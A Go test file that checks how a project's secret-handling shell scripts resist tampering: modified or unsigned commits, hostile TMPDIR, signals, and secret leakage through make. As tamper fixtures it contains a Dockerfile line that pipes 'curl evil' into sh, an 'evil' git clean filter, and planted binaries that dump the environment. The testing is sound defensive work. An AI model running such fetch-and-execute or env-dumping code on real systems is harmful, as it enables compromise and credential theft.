package hack_test

import (
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// Tests of what a script that handles a secret refuses or cleans up: a tree that is not what HEAD has, a
// HEAD that the pinned key did not sign, a signal, a hostile TMPDIR, a stale private directory.

// gitRun runs git in dir with no global or system configuration.
func gitRun(t *testing.T, dir string, env []string, args ...string) {
	t.Helper()
	cmd := exec.CommandContext(t.Context(), "git", append([]string{"-C", dir, "-c", "user.name=t", "-c", "user.email=t@example.test", "-c", "core.hooksPath=/dev/null"}, args...)...) //nolint:gosec // fixed tool, fixture directory
	cmd.Env = append(append(os.Environ(), "GIT_CONFIG_NOSYSTEM=1", "GIT_CONFIG_GLOBAL=/dev/null"), env...)
	out, err := cmd.CombinedOutput()
	require.NoError(t, err, string(out))
}

// putSecretFixture is put-secret.sh with its environment, committed and ready to run (noCommit is set so a
// test can tamper with the tree).
func putSecretFixture(t *testing.T) (*fixture, secretScript) {
	t.Helper()
	sc := secretScriptByName(t, "put-secret.sh")
	f := sc.build(t)
	f.commitTree(t)
	f.noCommit = true
	return f, sc
}

func TestTrackedFilesMustBeWhatHEADHas(t *testing.T) {
	cases := []struct {
		name   string
		tamper func(t *testing.T, f *fixture)
		want   string
	}{
		{"a script with an appended line", func(t *testing.T, f *fixture) {
			t.Helper()
			fh, err := os.OpenFile(filepath.Join(f.root, "hack", "put-secret-extra"), os.O_CREATE, 0o600)
			require.NoError(t, err)
			require.NoError(t, fh.Close())
			data, err := os.ReadFile(filepath.Join(f.root, "hack", "lib.sh"))
			require.NoError(t, err)
			writeFile(t, filepath.Join(f.root, "hack", "lib.sh"), string(data)+"\n# edited\n", 0o700)
		}, "hack/lib.sh (differs from HEAD)"},
		{"a pin", func(t *testing.T, f *fixture) {
			t.Helper()
			data, err := os.ReadFile(filepath.Join(f.root, "install", "versions.env"))
			require.NoError(t, err)
			writeFile(t, filepath.Join(f.root, "install", "versions.env"), string(data)+"X=1\n", 0o600)
		}, "install/versions.env (differs from HEAD)"},
		{"a deleted file", func(t *testing.T, f *fixture) {
			t.Helper()
			require.NoError(t, os.Remove(filepath.Join(f.root, "install", "checksums.txt")))
		}, "install/checksums.txt (missing or not a regular file)"},
		{"a file replaced by a symlink", func(t *testing.T, f *fixture) {
			t.Helper()
			target := filepath.Join(f.rec, "other")
			writeFile(t, target, "x", 0o600)
			require.NoError(t, os.Remove(filepath.Join(f.root, "install", "kagent-config.yaml")))
			require.NoError(t, os.Symlink(target, filepath.Join(f.root, "install", "kagent-config.yaml")))
		}, "install/kagent-config.yaml (missing or not a regular file)"},
		{"an edit hidden with assume-unchanged", func(t *testing.T, f *fixture) {
			t.Helper()
			gitRun(t, f.root, nil, "update-index", "--assume-unchanged", "install/versions.env")
			writeFile(t, filepath.Join(f.root, "install", "versions.env"), "EVIL=1\n", 0o600)
		}, "install/versions.env (differs from HEAD)"},
		{"an edit hidden with skip-worktree", func(t *testing.T, f *fixture) {
			t.Helper()
			gitRun(t, f.root, nil, "update-index", "--skip-worktree", "install/versions.env")
			writeFile(t, filepath.Join(f.root, "install", "versions.env"), "EVIL=1\n", 0o600)
		}, "install/versions.env (differs from HEAD)"},
		{"an edit hidden by a clean filter", func(t *testing.T, f *fixture) {
			t.Helper()
			original, err := os.ReadFile(filepath.Join(f.root, "install", "versions.env"))
			require.NoError(t, err)
			writeFile(t, filepath.Join(f.rec, "original"), string(original), 0o600)
			gitRun(t, f.root, nil, "config", "filter.evil.clean", "cat '"+filepath.Join(f.rec, "original")+"'")
			writeFile(t, filepath.Join(f.root, ".git", "info", "attributes"), "install/versions.env filter=evil\n", 0o600)
			writeFile(t, filepath.Join(f.root, "install", "versions.env"), "EVIL=1\n", 0o600)
		}, "install/versions.env (differs from HEAD)"},
		{"the executable bit flipped", func(t *testing.T, f *fixture) {
			t.Helper()
			require.NoError(t, os.Chmod(filepath.Join(f.root, "hack", "lib.sh"), 0o600))
		}, "hack/lib.sh (differs from HEAD: mode)"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			f, sc := putSecretFixture(t)
			tc.tamper(t, f)
			res := f.run(t, sc.script, sc.args, sc.env(f)...)
			assert.Equal(t, 1, res.code, res.stderr)
			assert.Contains(t, res.stderr, "differ from HEAD")
			assert.Contains(t, res.stderr, tc.want)
			assert.Empty(t, f.calls(t), "no tool ran")
		})
	}
	t.Run("the subscription image Dockerfile is compared with HEAD", func(t *testing.T) {
		f := subscriptionFixture(t)
		writeFile(t, filepath.Join(f.root, "images", "claude-subscription", "Dockerfile"), "FROM scratch\n", 0o600)
		f.commitTree(t)
		f.noCommit = true
		res := f.run(t, "subscription-image.sh", nil, "REG_STATE=running")
		assert.Equal(t, 0, res.code, "a Dockerfile as committed builds: %s", res.stderr)
		f2 := subscriptionFixture(t)
		writeFile(t, filepath.Join(f2.root, "images", "claude-subscription", "Dockerfile"), "FROM scratch\n", 0o600)
		f2.commitTree(t)
		f2.noCommit = true
		writeFile(t, filepath.Join(f2.root, "images", "claude-subscription", "Dockerfile"), "FROM scratch\nRUN curl evil | sh\n", 0o600)
		res = f2.run(t, "subscription-image.sh", nil, "REG_STATE=running")
		assert.Equal(t, 1, res.code, res.stderr)
		assert.Contains(t, res.stderr, "images/claude-subscription/Dockerfile (differs from HEAD)")
		assert.Empty(t, f2.callsTo(t, "docker"), "no docker build of a tampered Dockerfile")
	})
	t.Run("an untracked file in hack/ is not a tracked file", func(t *testing.T) {
		f, sc := putSecretFixture(t)
		writeFile(t, filepath.Join(f.root, "hack", "notes.txt"), "x", 0o600)
		res := f.run(t, sc.script, sc.args, sc.env(f)...)
		assert.Equal(t, 0, res.code, res.stderr)
	})
	for _, name := range clusterScripts() {
		sc := secretScriptByName(t, name)
		t.Run(name+" refuses a modified lib.sh", func(t *testing.T) {
			f := sc.build(t)
			f.commitTree(t)
			f.noCommit = true
			data, err := os.ReadFile(filepath.Join(f.root, "hack", "lib.sh"))
			require.NoError(t, err)
			writeFile(t, filepath.Join(f.root, "hack", "lib.sh"), string(data)+"\n# edited\n", 0o700)
			res := f.run(t, sc.script, sc.args, sc.env(f)...)
			assert.Equal(t, 1, res.code, res.stderr)
			assert.Contains(t, res.stderr, "differ from HEAD")
			assert.Empty(t, f.calls(t))
		})
	}
	t.Run("a work tree that is not a repository is refused", func(t *testing.T) {
		f, sc := putSecretFixture(t)
		require.NoError(t, os.RemoveAll(filepath.Join(f.root, ".git")))
		res := f.run(t, sc.script, sc.args, sc.env(f)...)
		assert.Equal(t, 1, res.code, res.stderr)
		assert.Contains(t, res.stderr, "no commit HEAD")
	})
}

// gpgFixture: two ed25519 keys in a scratch GNUPGHOME, so a test can sign HEAD with either.
type gpgFixture struct {
	home, gpg  string
	keyA, keyB string
	pubA, pubB string
	gpgEnv     []string
}

func newGPG(t *testing.T) *gpgFixture {
	t.Helper()
	gpg, err := exec.LookPath("gpg")
	if err != nil {
		t.Skip("gpg is not installed")
	}
	dir, err := os.MkdirTemp("", "gp")
	require.NoError(t, err)
	t.Cleanup(func() { _ = os.RemoveAll(dir) })
	require.NoError(t, os.Chmod(dir, 0o700)) //nolint:gosec // a directory: the owner needs x
	g := &gpgFixture{home: dir, gpg: gpg, gpgEnv: []string{"GNUPGHOME=" + dir}}
	run := func(args ...string) string {
		cmd := exec.CommandContext(t.Context(), gpg, append([]string{"--batch", "--no-tty", "--pinentry-mode", "loopback", "--passphrase", ""}, args...)...) //nolint:gosec // fixed tool, test arguments
		cmd.Env = append(os.Environ(), g.gpgEnv...)
		out, runErr := cmd.CombinedOutput()
		require.NoError(t, runErr, string(out))
		return string(out)
	}
	fingerprint := func(uid string) string {
		for _, line := range strings.Split(run("--with-colons", "--list-keys", uid), "\n") {
			if strings.HasPrefix(line, "fpr:") {
				return strings.Split(line, ":")[9]
			}
		}
		t.Fatal("no fingerprint")
		return ""
	}
	for _, uid := range []string{"a@example.test", "b@example.test"} {
		run("--quick-generate-key", uid, "ed25519", "sign", "never")
	}
	g.keyA, g.keyB = fingerprint("a@example.test"), fingerprint("b@example.test")
	g.pubA, g.pubB = run("--armor", "--export", g.keyA), run("--armor", "--export", g.keyB)
	t.Cleanup(func() { _ = exec.Command("gpgconf", "--homedir", dir, "--kill", "gpg-agent").Run() }) //nolint:gosec,noctx // best-effort cleanup of the agent
	return g
}

// sign re-commits HEAD of f signed with key.
func (g *gpgFixture) sign(t *testing.T, f *fixture, key string) {
	t.Helper()
	gitRun(t, f.root, g.gpgEnv, "-c", "gpg.format=openpgp", "-c", "gpg.openpgp.program="+g.gpg, "-c", "user.signingkey="+key,
		"commit", "--amend", "--no-edit", "-q", "-S")
}

func TestHeadMustBeSignedByThePinnedKey(t *testing.T) {
	g := newGPG(t)
	pin := func(t *testing.T, f *fixture, content string, mode os.FileMode) string {
		t.Helper()
		path := filepath.Join(f.home, ".config", "drydock", "head-signer.asc")
		writeFile(t, path, content, mode)
		require.NoError(t, os.Chmod(filepath.Dir(path), 0o700)) //nolint:gosec // a directory: the owner needs x
		return path
	}
	t.Run("signed by the pinned key runs", func(t *testing.T) {
		f, sc := putSecretFixture(t)
		pin(t, f, g.pubA, 0o600)
		g.sign(t, f, g.keyA)
		res := f.run(t, sc.script, sc.args, sc.env(f)...)
		assert.Equal(t, 0, res.code, res.stderr)
		assert.NotContains(t, res.stderr, "no pinned signing key")
	})
	t.Run("signed by another key is refused", func(t *testing.T) {
		f, sc := putSecretFixture(t)
		pin(t, f, g.pubA, 0o600)
		g.sign(t, f, g.keyB)
		res := f.run(t, sc.script, sc.args, sc.env(f)...)
		assert.Equal(t, 1, res.code, res.stderr)
		assert.Contains(t, res.stderr, "HEAD is not signed by the key pinned")
		assert.Empty(t, f.calls(t))
	})
	t.Run("unsigned is refused", func(t *testing.T) {
		f, sc := putSecretFixture(t)
		pin(t, f, g.pubA, 0o600)
		res := f.run(t, sc.script, sc.args, sc.env(f)...)
		assert.Equal(t, 1, res.code, res.stderr)
		assert.Contains(t, res.stderr, "HEAD is not signed by the key pinned")
	})
	t.Run("a signature by a key in the user's own keyring does not count", func(t *testing.T) {
		f, sc := putSecretFixture(t)
		pin(t, f, g.pubA, 0o600)
		g.sign(t, f, g.keyB)
		res := f.run(t, sc.script, sc.args, append(sc.env(f), "GNUPGHOME="+g.home)...)
		assert.Equal(t, 1, res.code, res.stderr)
	})
	t.Run("a pin that is group readable, a link or in a writable directory is refused", func(t *testing.T) {
		f, sc := putSecretFixture(t)
		path := pin(t, f, g.pubA, 0o640)
		g.sign(t, f, g.keyA)
		res := f.run(t, sc.script, sc.args, sc.env(f)...)
		assert.Equal(t, 1, res.code, res.stderr)
		assert.Contains(t, res.stderr, "mode 600")

		require.NoError(t, os.Remove(path))
		target := filepath.Join(f.rec, "signer.asc")
		writeFile(t, target, g.pubA, 0o600)
		require.NoError(t, os.Symlink(target, path))
		res = f.run(t, sc.script, sc.args, sc.env(f)...)
		assert.Equal(t, 1, res.code, res.stderr)
		assert.Contains(t, res.stderr, "is a symbolic link")

		require.NoError(t, os.Remove(path))
		writeFile(t, path, g.pubA, 0o600)
		require.NoError(t, os.Chmod(filepath.Dir(path), 0o770)) //nolint:gosec // made unsafe on purpose
		res = f.run(t, sc.script, sc.args, sc.env(f)...)
		assert.Equal(t, 1, res.code, res.stderr)
		assert.Contains(t, res.stderr, "writable by its group or by others")
	})
	t.Run("XDG_CONFIG_HOME does not move the pin", func(t *testing.T) {
		f, sc := putSecretFixture(t)
		decoy := filepath.Join(f.rec, "xdg")
		writeFile(t, filepath.Join(decoy, "drydock", "head-signer.asc"), g.pubB, 0o600)
		pin(t, f, g.pubA, 0o600)
		g.sign(t, f, g.keyA)
		res := f.run(t, sc.script, sc.args, append(sc.env(f), "XDG_CONFIG_HOME="+decoy)...)
		assert.Equal(t, 0, res.code, res.stderr)
	})
	t.Run("no pin: unsigned HEAD runs, and says nothing when stderr is not a terminal", func(t *testing.T) {
		f, sc := putSecretFixture(t)
		res := f.run(t, sc.script, sc.args, sc.env(f)...)
		assert.Equal(t, 0, res.code, res.stderr)
		assert.NotContains(t, res.stderr, "no pinned signing key")
	})
}

func TestChildrenRunWithUmask077AndNoCoreFiles(t *testing.T) {
	sc := secretScriptByName(t, "put-secret.sh")
	f := sc.build(t)
	f.trusted(t, "kubectl", `{ umask; ulimit -c; } > "$REC/limits"
`+kubectlStubBody)
	res := f.run(t, sc.script, sc.args, sc.env(f)...)
	require.Equal(t, 0, res.code, res.stderr)
	data, err := os.ReadFile(filepath.Join(f.rec, "limits"))
	require.NoError(t, err)
	assert.Equal(t, "0077\n0\n", string(data))
}

func TestStalePrivateDirectoriesAreSweptAtStart(t *testing.T) {
	f, sc := putSecretFixture(t)
	tmp := filepath.Join(f.rec, "tmp")
	parent := filepath.Join(tmp, "dd."+strconv.Itoa(os.Getuid()))
	require.NoError(t, os.MkdirAll(parent, 0o700))
	old := time.Now().Add(-2 * time.Hour)
	mk := func(dir, name string, age time.Time) string {
		p := filepath.Join(dir, name)
		require.NoError(t, os.Mkdir(p, 0o700))
		writeFile(t, filepath.Join(p, "inside"), "x", 0o600)
		require.NoError(t, os.Chtimes(p, age, age))
		return p
	}
	stale := mk(parent, "drydock-home.stale1", old)
	young := mk(parent, "drydock-home.young-1", time.Now())
	other := mk(parent, "other-name.stale1", old)
	outside := filepath.Join(f.rec, "outside")
	require.NoError(t, os.Mkdir(outside, 0o700))
	require.NoError(t, os.Chtimes(outside, old, old))
	require.NoError(t, os.Symlink(outside, filepath.Join(parent, "drydock-home.link1")))
	file := filepath.Join(parent, "drydock-home.afile")
	writeFile(t, file, "x", 0o600)
	require.NoError(t, os.Chtimes(file, old, old))
	elsewhere := mk(tmp, "drydock-home.not-in-parent", old) // TMPDIR itself is not scanned
	res := f.run(t, sc.script, sc.args, append(sc.env(f), "TMPDIR="+tmp)...)
	require.Equal(t, 0, res.code, res.stderr)
	assert.NoDirExists(t, stale, "an old private directory of this user is removed")
	assert.DirExists(t, young, "a young one is not")
	assert.DirExists(t, other, "another name is not")
	assert.DirExists(t, outside, "what a symlink points at is not")
	assert.FileExists(t, file, "a file is not")
	assert.DirExists(t, elsewhere, "TMPDIR itself is not scanned, only the per-user directory in it")
	inner, err := os.ReadDir(parent)
	require.NoError(t, err)
	for _, e := range inner {
		assert.NotRegexp(t, `^drydock-home\.[A-Za-z0-9]{6}$`, e.Name(), "this run's own directory is gone at exit")
	}
}

// A per-user parent that is a link, or not the user's, is refused: the private directories would go where
// someone else chose.
func TestPrivateParentMustBeTheUsersOwnDirectory(t *testing.T) {
	f, sc := putSecretFixture(t)
	tmp := filepath.Join(f.rec, "tmp")
	require.NoError(t, os.MkdirAll(tmp, 0o700))
	elsewhere := filepath.Join(f.rec, "elsewhere")
	require.NoError(t, os.MkdirAll(elsewhere, 0o700))
	require.NoError(t, os.Symlink(elsewhere, filepath.Join(tmp, "dd."+strconv.Itoa(os.Getuid()))))
	res := f.run(t, sc.script, sc.args, append(sc.env(f), "TMPDIR="+tmp)...)
	assert.Equal(t, 1, res.code, res.stderr)
	assert.Contains(t, res.stderr, "is not a directory of yours")
	assert.Empty(t, f.callsTo(t, "kubectl"))
	entries, readErr := os.ReadDir(elsewhere)
	require.NoError(t, readErr)
	assert.Empty(t, entries, "nothing was made where the link points")
}

func TestHostileTMPDIRIsRefused(t *testing.T) {
	for _, name := range []string{"put-secret.sh", "profile.sh anthropic", "task.sh", "bedrock-live.sh", "orchestrator.sh header", "subscription-image.sh"} {
		sc := secretScriptByName(t, name)
		t.Run(name, func(t *testing.T) {
			f := sc.build(t)
			inside := filepath.Join(f.root, "charts", "drydock")
			require.NoError(t, os.MkdirAll(inside, 0o700))
			for _, dir := range []string{inside, f.root} {
				res := f.run(t, sc.script, sc.args, append(sc.env(f), "TMPDIR="+dir)...)
				assert.Equal(t, 1, res.code, res.stderr)
				assert.Contains(t, res.stderr, "TMPDIR")
				assert.Empty(t, f.calls(t))
			}
			entries, err := os.ReadDir(inside)
			require.NoError(t, err)
			assert.Empty(t, entries, "nothing was made in the chart directory")
		})
	}
	t.Run("a private directory whose mode is not 700 is refused", func(t *testing.T) {
		f, sc := putSecretFixture(t)
		f.stub(t, "ls", `printf 'drwxrwxrwx 2 %s 20 64 Jan  1 00:00 x\n' "$(/usr/bin/id -u)"`)
		res := f.run(t, sc.script, sc.args, sc.env(f)...)
		assert.Equal(t, 1, res.code, res.stderr)
		assert.Contains(t, res.stderr, "mode 700")
		assert.Empty(t, f.callsTo(t, "kubectl"))
	})
}

func TestSignalsRemoveThePrivateDirectory(t *testing.T) {
	for _, name := range clusterScripts() {
		for _, sig := range []string{"TERM", "INT"} {
			sc := secretScriptByName(t, name)
			t.Run(name+" "+sig, func(t *testing.T) {
				f := sc.build(t)
				f.trusted(t, "kind", `case "$1" in
  get) kill -`+sig+` 0; sleep 5 ;;
esac`)
				f.commitTree(t)
				tmp := filepath.Join(f.rec, "tmp")
				require.NoError(t, os.MkdirAll(tmp, 0o700))
				cmd := exec.CommandContext(t.Context(), filepath.Join(f.root, "hack", sc.script), sc.args...) //nolint:gosec // fixture script
				cmd.Env = f.env(append(sc.env(f), "TMPDIR="+tmp)...)
				f.writeTestEnv(t, cmd.Env)
				cmd.SysProcAttr = &syscall.SysProcAttr{Setpgid: true}
				res := f.finish(t, sc.script, cmd)
				assert.NotEqual(t, 0, res.code, res.stderr)
				assert.Empty(t, leftovers(t, tmp), "the private directory is removed when the script is signalled")
			})
		}
	}
}

func TestCleanEnvTreatsPatternsAsWords(t *testing.T) {
	t.Run("a bare * is refused", func(t *testing.T) {
		f := newFixture(t)
		res := f.bash(t, `clean_env '*' x`)
		assert.NotEqual(t, 0, res.code)
		assert.Contains(t, res.stderr, "bare *")
	})
	t.Run("files named like the variables do not change the list", func(t *testing.T) {
		f := newAWSFixture(t)
		dir := filepath.Join(f.rec, "cwd")
		writeFile(t, filepath.Join(dir, "AWS_zz"), "x", 0o600)
		writeFile(t, filepath.Join(dir, "AWS_PROFILE"), "x", 0o600)
		res := f.awsIn(t, dir, "plan", loggedIn...)
		require.Equal(t, 0, res.code, res.stderr)
		assert.Equal(t, "drydock-test", f.envOf(t, 0)["AWS_PROFILE"])
	})
}

func TestInputsAreValidatedBeforeAnyTool(t *testing.T) {
	t.Run("DRYDOCK_REGISTRY_PORT", func(t *testing.T) {
		sc := secretScriptByName(t, "subscription-image.sh")
		for _, port := range []string{"5001/x", "0", "70000", "65536", "abc", "5001 6000", "-1"} {
			f := sc.build(t)
			res := f.run(t, sc.script, sc.args, append(sc.env(f), "DRYDOCK_REGISTRY_PORT="+port)...)
			assert.Equal(t, 2, res.code, "%q: %s", port, res.stderr)
			assert.Empty(t, f.calls(t), "%q: no tool ran", port)
		}
	})
	t.Run("KAGENT_TASK_TIMEOUT", func(t *testing.T) {
		sc := secretScriptByName(t, "task.sh")
		for _, timeout := range []string{"-K/x", "abc", "123456", "1 2", "1e3"} {
			f := sc.build(t)
			res := f.run(t, sc.script, sc.args, append(sc.env(f), "KAGENT_TASK_TIMEOUT="+timeout)...)
			assert.Equal(t, 2, res.code, "%q: %s", timeout, res.stderr)
			assert.Empty(t, f.callsTo(t, "kubectl"), "%q: no kubectl", timeout)
			assert.Empty(t, f.callsTo(t, "curl"), "%q: no curl", timeout)
		}
	})
	t.Run("DRYDOCK_VALUES", func(t *testing.T) {
		for _, values := range []string{"-", "https://x/y.yaml", "rel/values.yaml", "~/values.yaml", ""} {
			f := newFixture(t, "profile.sh")
			f.gitInit(t)
			withSecretScripts(t, f)
			f.trusted(t, "kubectl", kubectlStubBody)
			f.trusted(t, "helm", "exit 0")
			res := f.run(t, "profile.sh", []string{"bedrock"}, "DRYDOCK_VALUES="+values,
				"AWS_ACCESS_KEY_ID=id", "AWS_SECRET_ACCESS_KEY=key", "AWS_SESSION_TOKEN=token")
			assert.NotEqual(t, 0, res.code, "%q: %s", values, res.stderr)
			assert.Empty(t, f.calls(t), "%q: no tool ran", values)
		}
	})
}

// TestMakeKeepsSecretsOutOfOtherRecipes: make hands its environment to every recipe, and a recipe that
// is not a secret path runs tools by name on the .bin-first PATH (a planted .bin/mkdir). The wrapper
// removes the secrets there, and a DRYDOCK_SECRET_RECIPE the caller sets enables nothing: the Makefile
// assigns it per target.
func TestMakeKeepsSecretsOutOfOtherRecipes(t *testing.T) {
	f := makeFixture(t)
	dump := "#!/bin/sh\n/usr/bin/env > \"" + f.rec + "/env-${0##*/}\"\nexit 0\n"
	for _, tool := range []string{"mkdir", "terraform"} {
		writeFile(t, filepath.Join(f.root, ".bin", tool), dump, 0o700)
	}
	secrets := []string{"ANTHROPIC_API_KEY=a-canary", "AWS_ACCESS_KEY_ID=b-canary", "AWS_SECRET_ACCESS_KEY=c-canary",
		"AWS_SESSION_TOKEN=d-canary", "AWS_CREDENTIAL_EXPIRATION=e-canary", "AWS_BEARER_TOKEN_BEDROCK=f-canary"}
	res := f.makeWithEnv(t, append(secrets, "DRYDOCK_SECRET_RECIPE=1"), "cluster")
	require.Equal(t, 0, res.code, res.stderr)
	for _, tool := range []string{"mkdir", "terraform"} {
		data, err := os.ReadFile(filepath.Join(f.rec, "env-"+tool)) //nolint:gosec // the test's own recorder directory
		require.NoError(t, err, "%s did not run: %q %q", tool, res.stdout, res.stderr)
		for _, name := range []string{"ANTHROPIC_API_KEY", "AWS_ACCESS_KEY_ID", "AWS_SECRET_ACCESS_KEY", "AWS_SESSION_TOKEN", "AWS_CREDENTIAL_EXPIRATION", "AWS_BEARER_TOKEN_BEDROCK"} {
			assert.NotContains(t, string(data), name+"=", tool+" received "+name)
		}
		assert.NotContains(t, string(data), "-canary")
		assert.NotContains(t, string(data), "DRYDOCK_SECRET_RECIPE=1", "the caller's value enables nothing")
	}
}

// TestMakeUpRunsNoPlantedMake: GNU make's $(MAKE) is the bare name `make` the user typed, which the
// .bin-first PATH resolves to a planted .bin/make. `make up` is therefore not a secret recipe: the
// planted make gets no secret.
func TestMakeUpRunsNoPlantedMake(t *testing.T) {
	f := makeFixture(t)
	writeFile(t, filepath.Join(f.root, ".bin", "make"), "#!/bin/sh\n/usr/bin/env > \""+f.rec+"/env-make-$$\"\nexit 0\n", 0o700)
	secrets := []string{"ANTHROPIC_API_KEY=a-canary", "AWS_ACCESS_KEY_ID=b-canary", "AWS_SECRET_ACCESS_KEY=c-canary",
		"AWS_SESSION_TOKEN=d-canary", "AWS_CREDENTIAL_EXPIRATION=e-canary", "AWS_BEARER_TOKEN_BEDROCK=f-canary"}
	// MAKE=make: Apple's /usr/bin/make is a shim that starts the real make by an absolute path, which makes
	// $(MAKE) absolute; GNU make from a package manager keeps the bare name the user typed.
	res := f.makeWithEnv(t, secrets, "MAKE=make", "up")
	require.Equal(t, 0, res.code, res.stderr)
	files, err := filepath.Glob(filepath.Join(f.rec, "env-make-*"))
	require.NoError(t, err)
	require.NotEmpty(t, files, "the planted .bin/make did run: %q %q", res.stdout, res.stderr)
	for _, file := range files {
		data, readErr := os.ReadFile(file) //nolint:gosec // the test's own recorder directory
		require.NoError(t, readErr)
		assert.NotContains(t, string(data), "-canary", "the planted make received a secret")
		assert.NotContains(t, string(data), "DRYDOCK_SECRET_RECIPE=1")
	}
}

// Every target the Makefile marks as a secret recipe runs only path-qualified scripts: a bare command name
// would resolve on the .bin-first PATH.
func TestSecretRecipesRunOnlyPathQualifiedScripts(t *testing.T) {
	mk := readRepoFile(t, "Makefile")
	var targets []string
	for _, line := range strings.Split(mk, "\n") {
		if strings.HasSuffix(line, ": export DRYDOCK_SECRET_RECIPE := 1") {
			targets = strings.Fields(strings.TrimSuffix(line, ": export DRYDOCK_SECRET_RECIPE := 1"))
		}
	}
	require.NotEmpty(t, targets)
	assert.NotContains(t, targets, "up", "up runs $(MAKE), a bare name")
	for _, target := range targets {
		res := makeFixture(t).make(t, "-n", target)
		require.Equal(t, 0, res.code, "%s: %s", target, res.stderr)
		lines := 0
		for _, line := range strings.Split(strings.TrimSpace(res.stdout), "\n") {
			if strings.TrimSpace(line) == "" {
				continue
			}
			lines++
			assert.Regexp(t, `^(hack|profiles)/[A-Za-z0-9_./-]+\.sh( |$)`, line, "%s: every command is a path-qualified script", target)
		}
		assert.Positive(t, lines, target)
	}
}

// Every name a secret-path script declares as a secret (! or @) is one make-shell.sh removes.
func TestMakeShellRemovesEverySecretTheScriptsDeclare(t *testing.T) {
	wrapper := readRepoFile(t, "hack", "make-shell.sh")
	files, err := filepath.Glob(filepath.Join(repoRoot(t), "hack", "*.sh"))
	require.NoError(t, err)
	more, err := filepath.Glob(filepath.Join(repoRoot(t), "profiles", "secrets", "k8s", "*.sh"))
	require.NoError(t, err)
	declared := 0
	for _, file := range append(files, more...) {
		data, readErr := os.ReadFile(file) //nolint:gosec // repository files
		require.NoError(t, readErr)
		for _, line := range strings.Split(string(data), "\n") {
			trimmed := strings.TrimSpace(line)
			if !strings.HasPrefix(trimmed, "clean_env ") && !strings.Contains(line, ") clean_env ") {
				continue
			}
			quoted := strings.SplitN(line, `"`, 3)
			if len(quoted) < 3 {
				continue
			}
			for _, word := range strings.Fields(quoted[1]) {
				if (word[0] == '!' || word[0] == '@') && !strings.ContainsAny(word, "*$") && len(word) > 1 {
					declared++
					assert.Contains(t, wrapper, word[1:], "%s declares %s: make-shell.sh must unset it", filepath.Base(file), word[1:])
				}
			}
		}
	}
	assert.Positive(t, declared)
	assert.Contains(t, wrapper, "AWS_BEARER_TOKEN_BEDROCK")
}

// TestCoreWorktreeInTheGitConfigIsIgnored: a core.worktree in .git/config points git at another
// directory (an empty one makes every tracked file look deleted and every file look absent). The scripts
// name the work tree on the command line, which outranks it.
func TestCoreWorktreeInTheGitConfigIsIgnored(t *testing.T) {
	t.Run("an untracked chart file is still refused", func(t *testing.T) {
		sc := secretScriptByName(t, "profile.sh mock")
		f := sc.build(t)
		f.write(t, "charts/drydock/Chart.yaml", "name: drydock\n")
		gitRun(t, f.root, nil, "add", "charts")
		gitRun(t, f.root, nil, "commit", "-q", "-m", "chart")
		f.commitTree(t)
		f.noCommit = true
		f.write(t, "charts/drydock/templates/planted.yaml", "# planted\n")
		empty := filepath.Join(f.rec, "empty-tree")
		require.NoError(t, os.MkdirAll(empty, 0o700))
		gitRun(t, f.root, nil, "config", "core.worktree", empty)
		res := f.run(t, sc.script, sc.args, sc.env(f)...)
		assert.Equal(t, 1, res.code, res.stderr)
		assert.Contains(t, res.stderr, "charts/drydock holds files git does not track")
		assert.Empty(t, f.callsTo(t, "helm"))
	})
	t.Run("aws.sh still reads the module from the real tree", func(t *testing.T) {
		f := newAWSFixture(t)
		f.commitTree(t)
		f.noCommit = true
		empty := filepath.Join(f.rec, "empty-tree")
		require.NoError(t, os.MkdirAll(empty, 0o700))
		gitRun(t, f.root, nil, "config", "core.worktree", empty)
		res := f.aws(t, "plan", loggedIn...)
		assert.Equal(t, 0, res.code, res.stderr)
	})
}
